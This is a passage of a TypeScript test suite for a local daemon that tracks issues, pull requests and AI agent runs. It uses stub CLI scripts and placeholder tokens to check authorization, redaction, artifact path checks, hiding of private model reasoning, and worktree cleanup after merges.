import { it, expect, beforeEach, afterEach, describe, vi } from "vitest";
import {
  scratch,
  seed,
  sql,
  stored,
  writeTestCapacity,
  type Scratch,
} from "../testStore.ts";
import { retained } from "../fixtures/retained.ts";
import { Journal, hash } from "./journal.ts";
import { Observer, eventsOf } from "./observer.ts";
import { validator } from "./commands.ts";
import {
  deliveryIntent,
  mergeIntent,
  publish,
  pushIntent,
  pushRequest,
} from "./delivery.ts";
import { normalizeIssue } from "../normalize.ts";
import fs from "node:fs";
import path from "node:path";
import { execFileSync, spawn, type ChildProcess } from "node:child_process";
import { randomUUID } from "node:crypto";
import { once } from "node:events";
import { createServer } from "node:net";
import { setTimeout as wait } from "node:timers/promises";
import WebSocket from "ws";
import {
  findDatabase,
  closeAllStores,
  addComment,
  listIssues,
} from "../store.ts";
import { coerceFile } from "../registry.ts";
import { fileURLToPath } from "node:url";

let tmp: Scratch,
  capacityPreload: string,
  dir: string,
  id: string,
  old: string,
  plan: string,
  port: number;
let server: ChildProcess | undefined;
let base: string, headers: Record<string, string>, hostId: string;
const cli = fileURLToPath(new URL("../../bin/workgraphd", import.meta.url));
function start(active = false, env: NodeJS.ProcessEnv = {}) {
  const child = spawn(
    process.execPath,
    [
      "--import",
      capacityPreload,
      cli,
      "serve",
      active ? "--active" : "--observer",
    ],
    {
      env: {
        ...process.env,
        WORKGRAPHD_CONFIG_DIR: tmp.root,
        WORKGRAPHD_STATE_DIR: path.join(tmp.root, "state"),
        WORKGRAPHD_PORT: String(port),
        WORKGRAPHD_SANDBOX: tmp.root,
        PATH: tmp.root + ":" + process.env.PATH,
        ...env,
      },
    },
  );
  return child;
}
async function up(active = false, env: NodeJS.ProcessEnv = {}) {
  const child = (server = start(active, env));
  let error = "";
  child.stderr!.on("data", (x) => (error += x));
  await new Promise<void>((resolve, reject) => {
    child.stdout!.on("data", (line) => {
      if (String(line).includes("http://")) resolve();
    });
    child.once("exit", () => reject(Error("Unexpected exit " + error)));
  });
  const p = JSON.parse(
    fs.readFileSync(path.join(tmp.root, "profile.json"), "utf8"),
  );
  hostId = p.hostId;
  base = p.endpoint;
  headers = {
    authorization: "Bearer " + fs.readFileSync(p.tokenPath, "utf8").trim(),
    "content-type": "application/json",
  };
}
async function stop() {
  if (server && server.exitCode === null && server.signalCode === null) {
    const done = once(server, "exit");
    server.kill();
    await done;
  }
  server = undefined;
}
const get = (route: string) =>
  fetch(base + route, { headers }).then((r) => r.json()) as Promise<any>;
const post = async (body: unknown) => {
  const res = await fetch(base + "/commands", {
    headers,
    method: "POST",
    body: JSON.stringify(body),
  });
  return { status: res.status, body: (await res.json()) as any };
};
function check(schema: string, body: unknown) {
  const test = validator(schema);
  expect(test(body), JSON.stringify(test.errors)).toBe(true);
}
beforeEach(async () => {
  tmp = scratch();
  dir = tmp.repo("demo");
  capacityPreload = writeTestCapacity(tmp.root);
  const listener = createServer();
  listener.listen(0, "127.0.0.1");
  await once(listener, "listening");
  port = (listener.address() as { port: number }).port;
  listener.close();
  const decision = {
    workgraph_phase: "escalated",
    workgraph_lifecycle_version: 1,
    workgraph_decision_pending: true,
    workgraph_decision_id: "d17",
    workgraph_decision_question: "Keep v1 working?",
  };
  id = seed(dir, { title: "Format", status: "blocked", metadata: decision });
  const url = "https://github.com/example/demo/pull/12";
  old = seed(dir, {
    title: "Merged",
    metadata: {
      ...decision,
      workgraph_phase: "escalated",
      workgraph_lifecycle_version: 1,
      pwui_source_url: url,
    },
  });
  plan = seed(dir, {
    title: "Plan",
    metadata: {
      workgraph_phase: "plan_review",
      workgraph_lifecycle_version: 1,
    },
  });
  addComment(
    dir,
    plan,
    'workgraph-plan plan {"steps":[{"description":"Add tests"}]}',
  );
  const config = coerceFile({
    projects: [{ id: "demo", path: dir, name: "Demo" }],
    checks: { demo: { command: "true", setup: null } },
  });
  fs.writeFileSync(
    path.join(tmp.root, "registry.json"),
    JSON.stringify(config),
  );
  const at = new Date().toISOString();
  fs.writeFileSync(
    path.join(tmp.root, "pull-requests.json"),
    JSON.stringify({
      pullRequests: [{ url, state: "MERGED", mergedAt: at, checkedAt: at }],
    }),
  );
  for (const bin of ["pi", "gh"])
    fs.writeFileSync(
      path.join(tmp.root, bin),
      "#!/bin/sh\ntouch '" + tmp.root + "/spawned'\nexit 1\n",
      { mode: 0o700 },
    );
});
afterEach(async () => {
  await stop();
  tmp.cleanup();
});
it("archives failed and halted work but protects live runs and open decisions", async () => {
  const link = "https://github.com/example/demo/pull/33";
  const metadata = {
    workgraph_lifecycle_version: 1,
    workgraph_phase: "escalated",
    workgraph_followup_pr_url: link,
    workgraph_followup_at: "2026-01-10T12:00:00Z",
    workgraph_workspace_run_id: "original-run",
    workgraph_delivery: "manual",
  };
  const failed = seed(dir, { status: "blocked", metadata });
  const stopped = seed(dir, {
    metadata: { ...metadata, workgraph_phase: "draft", workgraph_halted: true },
  });
  const live = seed(dir, {
    status: "blocked",
    metadata: {
      ...metadata,
      lease_holder: "run/still-active",
      lease_epoch: 2,
      lease_expires_at: "2099-01-01T00:00:00Z",
    },
  });
  const uncertain = seed(dir, {
    metadata: {
      ...metadata,
      workgraph_phase: "draft",
      workgraph_halted: true,
      workgraph_halt_unconfirmed: true,
    },
  });
  await up(true);
  const card = async (ref: string) =>
    (await get("/projects/demo/issues/" + ref)).issue;
  const close = (target: any) =>
    post({
      hostId,
      commandId: randomUUID(),
      action: { kind: "close", target },
    });
  for (const ref of [live, uncertain, id, plan]) {
    const row = await card(ref);
    expect(row.actions).not.toContain("close");
    expect((await close(row.target)).status).toBe(409);
  }
  for (const ref of [failed, stopped]) {
    const row = await card(ref);
    expect(row.actions).toContain("close");
    expect((await close(row.target)).status).toBe(200);
    expect((await close(row.target)).status).toBe(409);
    expect(stored(dir, ref)).toMatchObject({
      status: "closed",
      metadata: {
        workgraph_delivery: "kept",
        workgraph_workspace_run_id: "original-run",
        workgraph_followup_pr_url: link,
        workgraph_phase: ref === failed ? "escalated" : "draft",
      },
    });
    expect(
      (await get("/work")).issues.some((i: any) => i.target.issueId === ref),
    ).toBe(false);
    const saved = await card(ref);
    expect(saved.displayState).toBe("done");
    expect(saved.attention).toBeUndefined();
    expect(saved.actions).not.toContain("deliver");
    expect(saved.actions).toContain("follow-up");
  }
});

describe("implementation reports", () => {
  function report() {
    const folder = path.join(
      tmp.piHome,
      "sessions",
      "--" + dir.slice(1).replace(/[/\\:]/g, "-") + "--",
      "subagent-artifacts",
    );
    fs.mkdirSync(folder, { recursive: true });
    const file = path.join(folder, randomUUID() + "_worker_0_output.md");
    const text =
      "## Changes\n" +
      "Built the package.\n".repeat(38) +
      "\n**Checks run**\n\nAll passed.\n\n**Risks**\n\nNot deployed.\n\n**Next step**\n\nInspect the diff.";
    fs.writeFileSync(file, text + "\n\ntoken=ghp_abcdefghi");
    const event = {
      role: "implementer",
      outcome: "success",
      executionId: "worker",
      workflowRunId: "run",
      artifacts: [
        file.replace("_output", "_input"),
        file,
        file.replace("_output.md", "_transcript.jsonl"),
      ],
      evidence: [text.slice(0, 500) + "…"],
    };
    const issueId = seed(dir, {
      title: "Finish build",
      status: "closed",
      metadata: {
        workgraph_lifecycle_version: 1,
        workgraph_phase: "accepted",
        workgraph_active_execution_id: event.executionId,
        workgraph_workflow_run_id: event.workflowRunId,
      },
    });
    const record = (data: typeof event) =>
      addComment(
        dir,
        issueId,
        "workgraph-lease run-completed " + JSON.stringify(data),
      );
    record(event);
    return {
      route: "/projects/demo/issues/" + issueId,
      event,
      record,
      text,
      file,
    };
  }
  it("shows the active reviewer instead of the author or a reviewer on another lease", async () => {
    const issueId = seed(dir, {
      status: "in_progress",
      metadata: {
        workgraph_lifecycle_version: 1,
        workgraph_phase: "reviewing",
        workgraph_active_execution_id: "author",
        workgraph_workflow_run_id: "current-run",
        lease_holder: "run/current",
        lease_epoch: 3,
        lease_expires_at: "2099-01-01T00:00:00Z",
      },
    });
    const state = path.join(tmp.root, "state");
    fs.mkdirSync(state, { recursive: true });
    const j = new Journal(path.join(state, "state.db"), () => {});
    const key = {
      projectId: "demo",
      issueId,
      runId: "current-run",
      leaseEpoch: 3,
      executionId: "author",
      role: "implementer",
    };
    const event = {
      kind: "message",
      summary: "done",
      at: new Date().toISOString(),
    };
    j.append(key, event, "succeeded");
    const reviewer = { ...key, executionId: "review", role: "reviewer" };
    j.append(reviewer, { ...event, summary: "Checking the change" }, "working");
    const late = { ...event, at: new Date(Date.now() + 1000).toISOString() };
    j.append(
      { ...reviewer, executionId: "other-lease", leaseEpoch: 2 },
      late,
      "succeeded",
    );
    j.append(
      { ...reviewer, executionId: "other-run", runId: "other" },
      late,
      "succeeded",
    );
    j.close();
    await up();
    const route = "/projects/demo/issues/" + issueId;
    const detail = await get(route);
    expect(detail.issue.current).toMatchObject({
      role: "reviewer",
      executionId: "review",
    });
    expect(
      (await get("/work")).issues.find(
        (item: any) => item.target.issueId === issueId,
      ).current,
    ).toEqual(detail.issue.current);
  });
  it("loads the saved public answer only in detail and ties it to the exact attempt", async () => {
    const { route, event, record, text, file } = report();
    record({ ...event, workflowRunId: "older", artifacts: [] });
    record({ ...event, executionId: "different", artifacts: [] });
    await up();
    const d = await get(route);
    check("Detail", d);
    expect(d.result).toBe(text + "\n\ntoken=[redacted]");
    expect(d.resultTraceId).toBe(
      d.executions.find(
        (r: any) => r.runId === "run" && r.executionId === "worker",
      ).traceId,
    );
    expect(JSON.stringify(d)).not.toContain(file);
    const snapshot = await get("/work?include=all");
    expect(
      snapshot.issues.some(
        (i: any) => i.target.issueId === d.issue.target.issueId,
      ),
    ).toBe(true);
    expect(JSON.stringify(snapshot)).not.toContain("Inspect the diff.");
    fs.unlinkSync(file);
    const missing = await get(route);
    expect(missing.issue.title).toBe("Finish build");
    expect(missing.result).toBeUndefined();
    expect(missing.resultTraceId).toBeUndefined();
  });
  it("includes the reviewer's public findings for the accepted tree and attempt", async () => {
    const tree = "a".repeat(40),
      baseTree = "b".repeat(40);
    const workflowRunId = "current",
      executionId = "review",
      summary = "pass with advisory";
    const issue = seed(dir, {
      status: "closed",
      metadata: {
        workgraph_lifecycle_version: 1,
        workgraph_phase: "accepted",
        workgraph_delivery: "manual",
        workgraph_workflow_run_id: workflowRunId,
        workgraph_base_tree: baseTree,
        workgraph_accepted_tree: tree,
        workgraph_result_tree: tree,
        workgraph_base_commit: "c".repeat(40),
        workgraph_last_verdict: summary,
      },
    });
    const note = {
      severity: "advisory",
      criterion: "Documentation",
      note: "Clarify behavior.",
      evidence: "Current example omits this.",
      citation: { path: "index.md", line: 22 },
    };
    const verdict = {
      workflowRunId,
      executionId,
      tree,
      summary,
      findings: [note],
      reviewerProvenance: "do not display",
    };
    const record = (v: object) =>
      addComment(dir, issue, "workgraph-verdict verdict " + JSON.stringify(v));
    record(verdict);
    record({
      ...verdict,
      executionId: "other",
      findings: [{ ...note, note: "unrelated" }],
    });
    addComment(
      dir,
      issue,
      "workgraph-proof stamp " +
        JSON.stringify({
          workflowRunId,
          tree,
          baseTree,
          check: "passed",
          verdict: { executionId, summary },
          gates: { "tree-binding": "pass", check: "pass", review: "pass" },
        }),
    );
    await up();
    const route = "/projects/demo/issues/" + issue;
    const d = await get(route);
    expect(d.review).toContain("index.md:22");
    expect(d.review).toContain(note.note);
    expect(d.review).toContain(note.evidence);
    expect(d.review).not.toMatch(/unrelated|do not display/);
    record({ ...verdict, tree: baseTree });
    expect((await get(route)).review).toBe(summary);
  });
  it("shows only the latest failed check after the current worker completed", async () => {
    const issue = seed(dir, {
      metadata: {
        workgraph_lifecycle_version: 1,
        workgraph_phase: "escalated",
        workgraph_active_execution_id: "exec",
        workgraph_workflow_run_id: "run",
      },
    });
    const receipt = (workflowRunId: string, tail: string, passed = false) =>
      addComment(
        dir,
        issue,
        "workgraph-proof receipt " +
          JSON.stringify({ workflowRunId, passed, log: { tail } }),
      );
    receipt("run", "previous attempt");
    addComment(
      dir,
      issue,
      'workgraph-lease run-completed {"role":"implementer","workflowRunId":"run","executionId":"exec","outcome":"success","evidence":["done"]}',
    );
    receipt("other", "other run");
    const route = "/projects/demo/issues/" + issue;
    await up();
    expect((await get(route)).failedCheckOutput).toBeUndefined();
    receipt("run", "No SDK found.\nsecret=private");
    expect((await get(route)).failedCheckOutput).toBe(
      "No SDK found.\nsecret=[redacted]",
    );
    receipt("run", "all passed", true);
    expect((await get(route)).failedCheckOutput).toBeUndefined();
  });
  it("refuses mismatched, linked, oversized or private artifacts", async () => {
    const { route, file, event, record, text } = report();
    await up();
    const unavailable = async () =>
      expect((await get(route)).result).toBeUndefined();
    fs.writeFileSync(file, "Unrelated output");
    await unavailable();
    fs.writeFileSync(file, text);
    fs.truncateSync(file, 1024 * 1024 + 1);
    await unavailable();
    const input = file.replace("_output", "_input");
    fs.writeFileSync(input, text);
    fs.unlinkSync(file);
    fs.symlinkSync(input, file);
    await unavailable();
    fs.unlinkSync(file);
    fs.linkSync(input, file);
    await unavailable();
    fs.unlinkSync(file);
    const other = path.join(tmp.root, path.basename(file));
    fs.writeFileSync(other, text);
    record({ ...event, artifacts: [other] });
    await unavailable();
    record({ ...event, artifacts: [input] });
    await unavailable();
    fs.writeFileSync(file, text);
    record({ ...event, outcome: "blocked" });
    await unavailable();
  });
  it("leaves reports out of metadata-only projects", async () => {
    const { route } = report();
    await up(false, { WORKGRAPHD_METADATA_ONLY: "demo" });
    const d = await get(route);
    expect(d.result).toBeUndefined();
    expect(d.resultTraceId).toBeUndefined();
  });
});
describe("post-merge worktrees", () => {
  async function refresh() {
    const res = await fetch(base + "/pull-requests/refresh", {
      method: "POST",
      headers,
      body: JSON.stringify({ hostId }),
    });
    expect(res.ok).toBe(true);
    await res.json();
  }
  it("waits for a merge, skips ignored files, retries without another GitHub call and remembers the retained branch", async () => {
    const { target, observed, git, branch } = retained(dir, tmp.root);
    const { checkout, issueId } = target;
    const route = "/projects/demo/issues/" + issueId;
    const env = { XDG_STATE_HOME: tmp.root, PWUI_GH_POLL_MS: "600000" };
    await up(false, env);
    expect((await get(route)).workspace).toBe(checkout);
    await stop();
    expect(fs.existsSync(checkout)).toBe(true);
    fs.writeFileSync(
      path.join(tmp.root, "pull-requests.json"),
      JSON.stringify({ pullRequests: [] }),
    );
    const gh = path.join(tmp.root, "gh");
    const reply = (state: string) =>
      fs.writeFileSync(
        gh,
        "#!/bin/sh\necho '" +
          JSON.stringify({
            ...observed,
            state,
            mergedAt: state === "MERGED" ? observed.mergedAt : null,
            headRefOid: target.commit,
          }) +
          "'\n",
      );
    reply("CLOSED");
    await up(true, env);
    await refresh();
    const before = await get(route);
    expect(before.issue.pullRequest.state).toBe("CLOSED");
    expect(before.worktreeCleanup).toBeUndefined();
    fs.writeFileSync(path.join(checkout, ".env"), "keep me");
    reply("MERGED");
    await refresh();
    const kept = await get(route);
    check("Detail", kept);
    expect(kept.worktreeCleanup).toMatchObject({
      state: "kept",
      reason: "Ignored files present.",
    });
    expect(kept.workspace).toBe(checkout);
    expect(fs.readFileSync(path.join(checkout, ".env"), "utf8")).toBe(
      "keep me",
    );
    fs.unlinkSync(path.join(checkout, ".env"));
    fs.writeFileSync(
      gh,
      "#!/bin/sh\ntouch '" + tmp.root + "/unexpected-call'\nexit 1\n",
    );
    await refresh();
    const done = await get(route);
    check("Detail", done);
    expect(done.worktreeCleanup.state).toBe("removed");
    expect(done.workspace).toBeUndefined();
    expect(fs.existsSync(checkout)).toBe(false);
    expect(git("rev-parse", branch)).toBe(target.commit);
    expect(stored(dir, issueId).status).toBe("closed");
    expect(fs.existsSync(path.join(tmp.root, "unexpected-call"))).toBe(false);
    await stop();
    await up(true, { ...env, PWUI_GH_POLL_MS: "0" });
    await refresh();
    expect((await get(route)).worktreeCleanup).toEqual(done.worktreeCleanup);
  }, 15000);
  it("retains the private task base, store and source while removing only its nested worktree", async () => {
    const taskId = "t-123456789ab",
      state = path.join(tmp.root, "state");
    const root = tmp.repo("state/tasks/" + taskId + "/checkout");
    const { target, git, branch } = retained(root, tmp.root);
    const source = tmp.repo("source");
    committed(source)(
      "remote",
      "add",
      "origin",
      "https://github.com/example/demo.git",
    );
    git("remote", "remove", "origin");
    const j = new Journal(path.join(state, "state.db"), () => {});
    j.db.exec(
      "CREATE TABLE host_tasks(id TEXT PRIMARY KEY, body TEXT NOT NULL)",
    );
    j.db.prepare("INSERT INTO host_tasks VALUES (?,?)").run(
      taskId,
      JSON.stringify({
        id: taskId,
        plan: {
          mode: "workflow",
          paths: [source],
          description: "Private task",
        },
        state: "delivered",
        closed: false,
        revision: 1,
        local: {
          issueId: target.issueId,
          workspace: target.checkout,
          published: { url: target.url, commit: target.commit },
        },
        turns: [
          {
            at: new Date().toISOString(),
            run: "original",
            input: "Implement",
            output: target.url,
          },
        ],
      }),
    );
    j.close();
    await up(true, { XDG_STATE_HOME: tmp.root, PWUI_GH_POLL_MS: "0" });
    await refresh();
    const detail = await get("/projects/tasks/issues/" + taskId);
    expect(detail.worktreeCleanup).toMatchObject({ state: "removed" });
    expect(detail.workspace).toBeUndefined();
    expect(fs.existsSync(target.checkout)).toBe(false);
    expect(fs.existsSync(path.join(source, "notes.txt"))).toBe(true);
    expect(fs.existsSync(path.join(root, "file.txt"))).toBe(true);
    expect(git("rev-parse", branch)).toBe(target.commit);
    expect(stored(root, target.issueId).status).toBe("closed");
  });
});
describe("boot and control", () => {
  it("accepts only a minimal private Slack heartbeat on the active host", async () => {
    await up(true);
    const status = {
      hostId,
      mode: "live",
      review: "team_review",
      work: "start-work",
      last: {
        at: new Date().toISOString(),
        action: "work",
        outcome: "accepted",
      },
    };
    const send = (extra = {}, client = "slack") =>
      fetch(base + "/slack/status", {
        method: "POST",
        headers: { ...headers, "x-workgraph-client": client },
        body: JSON.stringify({ ...status, ...extra }),
      });
    expect((await send({}, "cli")).status).toBe(403);
    expect((await send({ hostId: "other" })).status).toBe(400);
    expect((await send({ text: "secret" })).status).toBe(400);
    expect(
      (await send({ last: { ...status.last, user: "secret" } })).status,
    ).toBe(400);
    expect((await get("/meta")).slackReactions).toBeUndefined();
    const before = await get("/brief");
    expect((await send()).ok).toBe(true);
    const meta = await get("/meta");
    expect(meta.slackReactions).toEqual({
      seenAt: meta.slackLastSeen,
      mode: status.mode,
      work: status.work,
      review: status.review,
      last: status.last,
    });
    expect((await get("/brief")).cursor).toEqual(before.cursor);
    expect(fs.existsSync(path.join(tmp.root, "spawned"))).toBe(false);
    await stop();
    await up(true);
    expect((await get("/meta")).slackReactions).toBeUndefined();
  });
  it("keeps one read cursor across devices and restarts without consuming a later change or the archive", async () => {
    await up(true);
    const ack = (cursor: unknown, host = hostId) =>
      fetch(base + "/brief/read", {
        method: "POST",
        headers,
        body: JSON.stringify({ hostId: host, cursor }),
      });
    const first = await get("/brief");
    check("Brief", first);
    check("Stats", await get("/stats"));
    expect(first.needs.some((c: any) => c.issueId === id)).toBe(true);
    expect(first.updates.some((c: any) => c.issueId === old)).toBe(false);
    expect((await get("/brief")).cursor).toEqual(first.cursor);
    expect((await ack(first.cursor, "wrong")).status).toBe(400);
    expect((await ack({ ...first.cursor, through: 99999 })).status).toBe(409);
    const created = seed(dir, { title: "Added while reading" });
    for (
      let n = 0;
      n < 40 &&
      !(await get("/work")).issues.some(
        (c: any) => c.target.issueId === created,
      );
      n++
    )
      await wait(100);
    expect((await ack(first.cursor)).ok).toBe(true);
    const next = await get("/brief");
    expect(next.updates.map((c: any) => c.issueId)).toEqual([created]);
    expect((await ack(next.cursor)).ok).toBe(true);
    expect((await ack(first.cursor)).ok).toBe(true);
    await stop();
    await up(true);
    const again = await get("/brief");
    expect(again.cursor).toEqual(next.cursor);
    expect(again.updates).toEqual([]);
    expect(again.needs.some((c: any) => c.issueId === id)).toBe(true);
    expect((await get("/brief?hours=1")).updates.length).toBeGreaterThan(0);
    expect((await get("/brief?hours=0")).code).toBe("invalid_request");
    expect((await get("/brief")).updates).toEqual([]);
    expect(fs.existsSync(path.join(tmp.root, "spawned"))).toBe(false);
  }, 15000);
  it("observes without jobs or store writes, checks auth and refuses a second owner", async () => {
    closeAllStores();
    const file = findDatabase(dir)!,
      before = fs.readFileSync(file);
    await up();
    for (const route of ["/stats", "/brief"])
      expect((await fetch(base + route, { headers })).status).toBe(403);
    expect((await fetch(base + "/work")).status).toBe(401);
    expect(
      (
        await fetch(base + "/work", {
          headers: { ...headers, origin: "https://wrong.invalid" },
        })
      ).status,
    ).toBe(403);
    const snap = await get("/work");
    check("Snapshot", snap);
    expect(
      snap.issues.filter((i: any) => i.attention?.kind === "decision"),
    ).toHaveLength(1);
    expect(
      snap.issues.every(
        (i: any) => i.target.issueId !== old && !i.actions.length,
      ),
    ).toBe(true);
    expect((await post({})).status).toBe(403);
    expect((await once(start(true), "exit"))[0]).not.toBe(0);
    const ws = new WebSocket(base.replace("http:", "ws:") + "/changes", {
      headers,
    });
    const frame = JSON.parse(String((await once(ws, "message"))[0]));
    check("Change", frame);
    expect(frame.topic).toBe("ready");
    ws.close();
    await stop();
    expect(fs.readFileSync(file)).toEqual(before);
    expect(fs.existsSync(path.join(tmp.root, "spawned"))).toBe(false);
  }, 15000);
  it("serializes two devices, persists a stopped project, and recovers the same receipt", async () => {
    await up(true);
    const snap = await get("/work");
    check("Snapshot", snap);
    const archived = (await get("/work?include=all")).issues.find(
      (i: any) => i.target.issueId === old,
    );
    expect(archived.displayState).toBe("done");
    expect(archived.attention).toBeUndefined();
    expect(archived.actions).not.toContain("answer");
    const issue = snap.issues.find((i: any) => i.target.issueId === id);
    const stopResult = await post({
      hostId,
      commandId: randomUUID(),
      action: {
        kind: "stop-coordinator",
        projectId: "demo",
        version: snap.projects[0].version,
      },
    });
    expect(stopResult.body.state).toBe("applied");
    const req = {
      hostId,
      commandId: randomUUID(),
      action: {
        kind: "answer",
        decisionId: "d17",
        target: issue.target,
        instructions: "Keep v1",
      },
    };
    expect(
      (await post({ ...req, action: { ...req.action, extra: "bad" } })).status,
    ).toBe(400);
    const [a, b] = await Promise.all([
      post(req),
      post({ ...req, commandId: randomUUID() }),
    ]);
    expect([a.status, b.status].sort()).toEqual([200, 409]);
    const applied = a.status === 200 ? a : b;
    check("Receipt", applied.body);
    expect(applied.body.warnings[0]).toContain("stopped");
    expect(stored(dir, id).metadata.workgraph_decision_pending).toBe(false);
    const target = snap.issues.find((i: any) => i.target.issueId === plan);
    const approval = {
      kind: "approve-plan",
      target: target.target,
      planId: target.attention.planId,
    };
    expect(
      (
        await post({
          hostId,
          commandId: randomUUID(),
          action: { ...approval, planId: "other" },
        })
      ).status,
    ).toBe(409);
    expect(
      (await post({ hostId, commandId: randomUUID(), action: approval }))
        .status,
    ).toBe(200);
    expect(stored(dir, plan).metadata.workgraph_plan_approved).toBe(true);
    await stop();
    await up(true);
    expect((await get("/work")).projects[0].autoPaused).toBe(true);
    expect(
      (await post({ ...req, commandId: applied.body.commandId })).body,
    ).toEqual(applied.body);
    expect(
      (
        await post({
          ...req,
          action: { ...req.action, instructions: "Changed" },
        })
      ).body.code,
    ).toBe("id_conflict");
    expect(fs.existsSync(path.join(tmp.root, "spawned"))).toBe(false);
  }, 15000);
});
it("replays past the activity ring, distinguishes roles, retires old cursors and guards unknown commands", () => {
  const file = path.join(tmp.root, "state.db");
  let j = new Journal(file, () => {});
  const key = {
    projectId: "p",
    issueId: id,
    runId: "r",
    executionId: "e",
    role: "reviewer",
  };
  const at = new Date(Date.now() - 3 * 86400000).toISOString();
  const row = {
    at,
    kind: "message",
    summary: "\u001b[2J token=ghp_abcdefghijkl",
  };
  const t = j.append(key, row, "working", "0");
  for (let n = 1; n < 255; n++)
    j.append(key, { ...row, summary: String(n) }, "working", String(n));
  j.append({ ...key, executionId: "e2" }, row, "failed");
  j.append({ ...key, runId: "r2" }, row, "finished");
  const cmd = randomUUID();
  j.reserve(
    {
      hostId: "h",
      commandId: cmd,
      state: "pending",
      summary: "pending",
      results: [],
      warnings: [],
    },
    "digest",
    "scope",
  );
  j.close();
  j = new Journal(file, () => {});
  j.append(key, row, "working", "0");
  expect(j.executions("p", id)).toHaveLength(3);
  const page = j.page(t, 0, 100);
  check("EventPage", page);
  expect(page.events[0].summary).not.toMatch(/ghp_|\x1b/);
  expect(j.page(t, 100, 500).events).toHaveLength(155);
  expect(j.receipt(cmd)?.body.state).toBe("unknown");
  expect(j.unknown()).toHaveLength(1);
  j.prune(Date.now());
  expect(() => j.page(t, 0, 1)).toThrow("expired");
  j.append(key, row, "working", "0");
  expect(j.page(t, 255, 1).events).toEqual([]);
  j.close();
});
it("holds partial session lines and preserves only allowlisted public messages", () => {
  const key = {
    projectId: "demo",
    issueId: id,
    runId: "r",
    executionId: "e",
    role: "implementer",
  };
  const j = new Journal(":memory:", () => {}),
    o = new Observer(j);
  const root = path.join(tmp.piHome, "sessions");
  fs.mkdirSync(root);
  const file = path.join(root, "demo.jsonl");
  const msg = {
    message: {
      role: "assistant",
      content: [
        { type: "thinking", thinking: "private" },
        { type: "text", text: "Public" },
      ],
    },
  };
  fs.writeFileSync(file, JSON.stringify(msg) + "\n" + JSON.stringify(msg));
  o.read(key, file);
  o.read(key, file);
  const t = hash("demo", id, "r", "e");
  expect(j.page(t, 0, 100).events).toHaveLength(1);
  fs.appendFileSync(file, "\n");
  o.read(key, file);
  expect(j.page(t, 0, 100).events).toHaveLength(2);
  expect(JSON.stringify(eventsOf(msg))).not.toContain("private");
  const link = path.join(root, "link.jsonl");
  fs.symlinkSync(file, link);
  expect(() => o.read(key, link)).toThrow();
  j.close();
});

it.each([false, true])(
  "resolves and deduplicates one PR without writing to GitHub (review only %s)",
  async (isolated) => {
    const { execFileSync } = await import("node:child_process");
    execFileSync("git", ["init", "-q", dir]);
    execFileSync("git", [
      "-C",
      dir,
      "remote",
      "add",
      "origin",
      "https://github.com/example/demo.git",
    ]);
    const url = "https://github.com/example/demo/pull/91";
    const head = "a".repeat(40);
    const pr = JSON.stringify({
      url,
      number: 91,
      headRefName: "topic",
      headRepositoryOwner: { login: "example" },
      headRepository: { name: "demo" },
      headRefOid: head,
      state: "OPEN",
      title: "Example",
    });
    fs.writeFileSync(
      path.join(tmp.root, "gh"),
      `#!/bin/sh
echo "$1 $2" >> "${tmp.root}/gh.log"
case "$1 $2" in
"pr list"|"pr view") echo '${pr}' ;;
"pr diff") echo "+ example" ;;
*) exit 1;;
esac
`,
    );
    fs.writeFileSync(
      path.join(tmp.root, "pi"),
      `#!/bin/sh
echo "$*" >> "${tmp.root}/pi.log"
cat > "${tmp.root}/pi-input"
echo '{"type":"tool_execution_start","toolName":"read","toolCallId":"x","args":{"path":"example.ts"}}'
echo '{"type":"tool_execution_end","toolName":"read","toolCallId":"x","result":{"content":[{"type":"text","text":"OK"}]}}'
echo '{"type":"message_end","message":{"role":"assistant","model":"fake","content":[{"type":"thinking","thinking":"private"},{"type":"text","text":"One finding"}]}}'
`,
    );
    await up(
      true,
      isolated
        ? {
            WORKGRAPHD_REVIEW_URL: url,
            WORKGRAPHD_REVIEW_HEAD: head,
            WORKGRAPH_STORE: "repo",
          }
        : {},
    );
    if (isolated) {
      const meta = await get("/meta");
      expect(meta.commands).toEqual(["review", "review-again"]);
      expect(meta.capabilities).toContain("review-session");
      const snap = await get("/work");
      const pending = snap.issues.find((i: any) => i.target.issueId === id);
      expect(pending.actions).toEqual([]);
      for (const action of [
        {
          kind: "answer",
          target: pending.target,
          decisionId: "d17",
          instructions: "Wrong project",
        },
        {
          kind: "start-coordinator",
          projectId: "demo",
          version: snap.projects[0].version,
        },
        { kind: "review", projectId: "demo", url: url + "1", headSha: head },
      ])
        expect(
          (await post({ hostId, commandId: randomUUID(), action })).status,
        ).toBe(403);
      expect(fs.existsSync(path.join(tmp.root, "pi.log"))).toBe(false);
      expect(fs.existsSync(path.join(tmp.root, "gh.log"))).toBe(false);
    }
    const targets = await get(
      "/review-targets?headRepository=example%2Fdemo&branch=topic",
    );
    expect(targets).toEqual([{ projectId: "demo", url, headSha: head }]);
    const action = { ...targets[0], kind: "review" };
    expect(
      (
        await post({
          hostId,
          commandId: randomUUID(),
          action: { ...action, headSha: "b".repeat(40) },
        })
      ).status,
    ).toBe(isolated ? 403 : 409);
    const reply = await post({ hostId, commandId: randomUUID(), action });
    expect(reply.status, JSON.stringify(reply.body)).toBe(200);
    const pathToCard = "/projects/demo/issues/" + reply.body.results[0].issueId;
    let d = await get(pathToCard);
    for (let n = 0; n < 60 && !d.review; n++) {
      await wait(50);
      d = await get(pathToCard);
    }
    check("Detail", d);
    expect(d.review).toBe("One finding");
    if (isolated) {
      expect(d.issue.actions).toEqual(["review", "review-again"]);
      for (const action of [
        {
          kind: "merge",
          target: d.issue.target,
          headSha: head,
          confirmed: true,
        },
        {
          kind: "review-again",
          target: d.issue.target,
          projectId: "demo",
          url,
          headSha: head,
        },
      ]) {
        const unsafe = await post({
          hostId,
          commandId: randomUUID(),
          action,
        });
        expect(unsafe.status).toBe(403);
      }
    }
    expect(d.issue.pullRequest.headSha).toBe(head);
    const page = await get("/traces/" + d.executions[0].traceId + "/events");
    check("EventPage", page);
    expect(
      page.events.some(
        (e: any) => e.kind === "tool-end" && e.toolCallId === "x",
      ),
    ).toBe(true);
    expect(JSON.stringify(page)).not.toContain("private");
    const again = await post({ hostId, commandId: randomUUID(), action });
    expect(again.body.results.at(-1).outcome).toBe("review-done");
    const args = fs.readFileSync(path.join(tmp.root, "pi.log"), "utf8");
    expect(args.match(/--no-session/g)).toHaveLength(1);
    expect(args).toContain(
      "--no-extensions --no-mcp --tools read,grep,find,ls",
    );
    if (isolated) {
      const feedback = {
        ...action,
        kind: "review-again",
        target: d.issue.target,
        instructions: "Check optional callers",
      };
      const request = { hostId, commandId: randomUUID(), action: feedback };
      expect(
        (
